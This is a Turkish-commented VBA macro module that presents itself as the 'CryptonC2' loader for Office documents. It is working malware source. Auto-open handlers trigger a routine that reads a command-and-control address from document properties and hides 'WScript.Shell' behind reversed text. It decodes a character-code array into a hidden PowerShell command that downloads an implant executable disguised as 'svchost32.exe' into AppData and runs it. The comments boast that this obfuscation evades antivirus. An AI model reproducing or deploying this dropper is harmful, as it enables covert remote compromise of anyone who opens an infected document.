Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Kaynakta powershell/URL/registry metni YOKTUR - calisma
'  aninda Chr() kodlarindan cozulur (AV dostu).
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    On Error Resume Next
    Dim v As Variant
    v = ""
    v = ActiveDocument.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ThisWorkbook.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ActivePresentation.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    GetC2 = CStr(v)
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim codes As Variant
    codes = Array(112,111,119,101,114,115,104,101,108,108,32,45,119,32,104,105,100,100,101,110, _
         32,45,110,111,112,32,45,99,32,34,36,102,61,36,101,110,118,58,97,112, _
         112,100,97,116,97,43,39,92,115,118,99,104,111,115,116,51,50,46,101,120, _
         101,39,59,40,78,101,119,45,79,98,106,101,99,116,32,78,101,116,46,87, _
         101,98,67,108,105,101,110,116,41,46,68,111,119,110,108,111,97,100,70,105, _
         108,101,40,39,37,85,37,47,105,109,112,108,97,110,116,46,101,120,101,39, _
         44,36,102,41,59,115,97,112,115,32,36,102,32,39,37,85,37,39,32,45, _
         119,32,104,34)
    Dim i As Long, s As String
    s = ""
    For i = LBound(codes) To UBound(codes)
        s = s & Chr(codes(i))
    Next i
    BuildCmd = Replace(s, "%U%", u)
End Function
